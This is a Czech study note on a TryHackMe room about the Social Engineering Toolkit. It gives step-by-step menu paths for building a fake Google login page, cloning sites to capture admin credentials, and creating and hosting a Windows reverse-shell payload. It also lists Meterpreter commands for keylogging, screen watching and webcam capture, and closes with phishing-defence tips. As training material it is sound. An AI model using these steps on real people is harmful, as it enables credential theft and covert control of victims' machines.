# SET (Social Engineering Toolkit)

TryHackMe: **FGP-SET**. Jak provést **[[phishing]]** útok nástrojem **[[SET]]** (Social Engineering Toolkit) na AttackBoxu. Vše jen pro **vzdělávací účely**.

## Co je phishing

- **[[phishing]]** (z angl. *fishing*) = internetový podvod na krádež citlivých údajů (hesla, čísla karet, bankovní údaje)
- útočník se vydává za **důvěryhodnou instituci** (banka, e-shop, úřad)
- postup: **nahození návnady** (naléhavý e-mail) → **falešná stránka** → **krádež dat**
- útočník zfalšuje **důvěryhodnou instituci / stránku**

## Nástroj SET

- **SET (Social Engineering Toolkit)** – open-source framework na simulaci útoků sociálního inženýrství ([[phishing]], [[spearphishing]] a další)
- slouží k **testování odolnosti** organizací, používají ho pentesteři
- předinstalovaný v **[[Kali Linux]]**
- repozitář: `github.com/trustedsec/social-engineer-toolkit`

### Postup – falešná přihlašovací stránka (Web Templates)

Cíl úkolu: zfalšovat přihlášení Googlu a získat údaje oběti.

1. spustit **AttackBox** a terminál
2. **změnit port** – SET spouští web server na portu 80, ten je na AttackBoxu obsazený → změnit na **8080** v `/etc/setoolkit/set.config`:
   `sudo sed -i 's/WEB_PORT=80/WEB_PORT=8080/' /etc/setoolkit/set.config`
3. spustit SET příkazem **`setoolkit`**
4. v menu: **1** (Social-Engineering Attacks) → **2** (Website Attack Vectors) → **3** (Credential Harvester) → **1** (Web Templates)
5. zadat **IP adresu** AttackBoxu (zjistit přes `ip addr`, rozhraní začíná `ens`), přidat `:8080`
6. vybrat šablonu (**Google**, možnost 2) → falešná stránka běží na portu 8080
7. oběť dostane odkaz, zadá údaje → objeví se v terminálu

### Klonování libovolné stránky (Website Cloner)

- místo šablony se vybere **website cloner (možnost 2)**
- zadá se **URL skutečné stránky**, kterou SET naklonuje
- použití: zfalšovat konkrétní web (např. admin panel) a získat přihlášení správce

### Získání přístupu k Windows ([[payload]] + [[Meterpreter]])

Oběti stačí stáhnout a spustit `.exe` → útočník má plnou kontrolu přes [[reverse shell]].

1. SET → **1** (Social-Engineering Attacks) → **4** (Create a Payload and Listener) → **2** (Windows payload)
2. zadat IP AttackBoxu a volný **port** (např. 4545) – přes něj [[payload]] komunikuje
3. payload se uloží do `/root/.set/payload.exe`, zapnout **listener**
4. payload hostovat na webu: zapnout **Apache2** (`sudo systemctl start apache2`, běží na portu **81**), zkopírovat `cp -r ~/.set/payload.exe /var/www/html`
5. oběť stáhne z `http://AttackBoxIP:81/payload.exe` a spustí → připojí se **[[Meterpreter]]** session
6. ovládání: `sessions` (výpis relací), `sessions 1` (přepnutí), `help` (příkazy)

| Příkaz v Meterpreteru | Co dělá |
| :-- | :-- |
| `sysinfo` | informace o počítači oběti |
| `shell` | přístup do CMD oběti |
| `keyscan_start` / `keyscan_dump` | [[keylogger|záznam klávesnice]] a jeho výpis |
| `screenshare` | sledování obrazovky oběti |
| webcam / mikrofon | živý záznam kamery a zvuku |

## Jak se bránit

- neotvírat přílohy a odkazy od **neznámých odesílatelů**, pravost ověřit na oficiálním webu
- kontrolovat **URL adresu** a symbol **zámku** (HTTPS) před zadáním údajů
- aktuální **antiphishingový software**
- sledovat novinky o podvodech
- při záplavě spamu zkontrolovat únik údajů na **haveibeenpwned.com** (únik Facebooku 2021 – 500 mil. uživatelů)

## Otázky z místnosti

*(nevyplněno – doplním sám)*

| Úkol | Otázka |
| :-- | :-- |
| 1 | Co útočník zfalšuje? |
| 2 | Jakým příkazem spustíme nástroj SET? |
| 3 | Jaký je tajný kód na admin panelu MTA? |
| 4 | Příkaz pro živý záznam z kamery oběti (Meterpreter) |

## Související

- [[02_Gophish]], [[01_Cyber_Kill_Chain]]
- [[phishing]], [[spearphishing]], [[payload]], [[Meterpreter]]
